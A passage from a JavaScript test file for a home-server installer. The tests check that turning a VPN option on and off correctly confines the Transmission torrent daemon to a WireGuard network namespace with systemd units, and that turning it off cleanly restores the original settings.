  const vpnUnits = ['wapa-box-vpn-netns.service', 'wapa-box-vpn-rpc.service', 'wapa-box-vpn-rpc.socket', 'wapa-box-vpn-watch.service', 'wapa-box-vpn.service'];
  // A plain install, then a rerun: nothing of the VPN, and the rerun doesn't touch Transmission.
  let r = trSection(sb, { vpn: false, active: 'transmission-daemon.service' });
  assert.equal(r.code, 0, r.out);
  r = trSection(sb, { vpn: false, active: 'transmission-daemon.service' });
  assert.equal(r.code, 0, r.out);
  const plain = r.settings;
  assert.deepEqual(r.units, ['wapa-box-peers.service', 'wapa-box-peers.timer'], 'no VPN units');
  assert.equal(r.dropin.length, 0, "Transmission's unit is as it was");
  assert.doesNotMatch(r.systemctl, /stop|vpn/, 'a rerun leaves Transmission running');
  assert.deepEqual(r.state, [], 'no VPN state');
  assert.equal(r.settings['port-forwarding-enabled'], true);
  assert.doesNotMatch(r.out, /VPN/);
  // On.
  r = trSection(sb, { vpn: true, active: 'transmission-daemon.service' });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.dropin, ['wapa-box-vpn.conf']);
  const dropin = fs.readFileSync(path.join(sb.dir, 'units', 'transmission-daemon.service.d', 'wapa-box-vpn.conf'), 'utf8');
  assert.match(dropin, /^NetworkNamespacePath=\/run\/netns\/wapa-vpn$/m);
  assert.match(dropin, /^Requires=wapa-box-vpn-netns\.service$/m);
  assert.match(dropin, /^BindReadOnlyPaths=\/etc\/netns\/wapa-vpn\/resolv\.conf:\/etc\/resolv\.conf \/etc\/netns\/wapa-vpn\/nsswitch\.conf:\/etc\/nsswitch\.conf$/m);
  for (const u of vpnUnits) assert.ok(r.units.includes(u), u);
  assert.match(r.unit('wapa-box-vpn-rpc.socket'), /^ListenStream=127\.0\.0\.1:9091$/m);
  assert.match(r.unit('wapa-box-vpn-rpc.service'), /^ExecStart=\/usr\/lib\/systemd\/systemd-socket-proxyd --exit-idle-time=5min 127\.0\.0\.1:9091$/m);
  assert.match(r.unit('wapa-box-vpn-rpc.service'), /^NetworkNamespacePath=\/run\/netns\/wapa-vpn$/m);
  assert.match(r.unit('wapa-box-vpn-watch.service'), /^Environment=TR_RPC=http:\/\/127\.0\.0\.1:9091\/transmission\/rpc$/m);
  assert.match(r.unit('wapa-box-vpn-watch.service'), /^Wants=wapa-box-vpn\.service$/m, 'its own restart of the tunnel mustn\'t stop it');
  assert.match(r.unit('wapa-box-vpn.service'), /^ExecStart=\/usr\/bin\/python3 -I \S+\/vpn up$/m);
  assert.equal(r.settings['port-forwarding-enabled'], false, "Transmission's own UPnP is off");
  assert.equal(r.settings['peer-port-random-on-start'], false);
  assert.equal(r.settings['rpc-bind-address'], '127.0.0.1', 'its remote control as before');
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(sb.state, 'vpn-before.json'), 'utf8')),
    { 'peer-port': 51413, 'port-forwarding-enabled': true }, 'what it had, and only that');
  assert.match(r.systemctl, /^stop transmission-daemon\.service$/m, 'it starts again inside the namespace');
  assert.match(r.systemctl, /^enable wapa-box-vpn-netns\.service wapa-box-vpn-rpc\.socket wapa-box-vpn\.service wapa-box-vpn-watch\.service$/m);
  assert.match(r.systemctl, /^start wapa-box-vpn-netns\.service wapa-box-vpn-rpc\.socket wapa-box-vpn\.service wapa-box-vpn-watch\.service$/m);
  // Again, with the watcher having moved the peer port: Transmission isn't stopped, and what it had
  // before the VPN is kept.
  const s = JSON.parse(fs.readFileSync(path.join(sb.dir, 'tr', 'settings.json'), 'utf8'));
  fs.writeFileSync(path.join(sb.dir, 'tr', 'settings.json'), JSON.stringify({ ...s, 'peer-port': 45678 }));
  r = trSection(sb, { vpn: true, active: 'transmission-daemon.service' });
  assert.equal(r.code, 0, r.out);
  assert.doesNotMatch(r.systemctl, /^stop /m, 'a rerun leaves the downloads alone');
  assert.equal(JSON.parse(fs.readFileSync(path.join(sb.state, 'vpn-before.json'), 'utf8'))['peer-port'], 51413);
  // Off: everything of it goes, and Transmission is as before.
  fs.writeFileSync(path.join(sb.state, 'vpn.json'), '{}');
  fs.writeFileSync(path.join(sb.state, 'vpn-state.json'), '{}');
  r = trSection(sb, { vpn: false, active: 'transmission-daemon.service' });
  assert.equal(r.code, 0, r.out);
  assert.match(r.systemctl, /^disable --now wapa-box-vpn-watch\.service wapa-box-vpn-rpc\.socket wapa-box-vpn-rpc\.service wapa-box-vpn\.service wapa-box-vpn-netns\.service$/m);
  assert.ok(r.systemctl.indexOf('disable --now wapa-box-vpn') < r.systemctl.indexOf('stop transmission-daemon.service'), 'the VPN goes first, so 9091 is free');
  assert.deepEqual(r.units, ['wapa-box-peers.service', 'wapa-box-peers.timer']);
  assert.ok(!fs.existsSync(path.join(sb.dir, 'units', 'transmission-daemon.service.d')), 'the drop-in and its folder are gone');
  assert.deepEqual(r.state, [], 'vpn-before.json and the status files are gone');
  assert.deepEqual(r.settings, plain, 'Transmission\'s settings are exactly as before the VPN');
  assert.match(r.out, /the WireGuard config stays/);
  // And a rerun off: nothing more.
  r = trSection(sb, { vpn: false, active: 'transmission-daemon.service' });
  assert.equal(r.code, 0, r.out);
  assert.equal(r.systemctl, 'cat transmission-daemon.service\ndaemon-reload\n', 'not stopped, nothing of the VPN');
  assert.deepEqual(r.settings, plain);
});
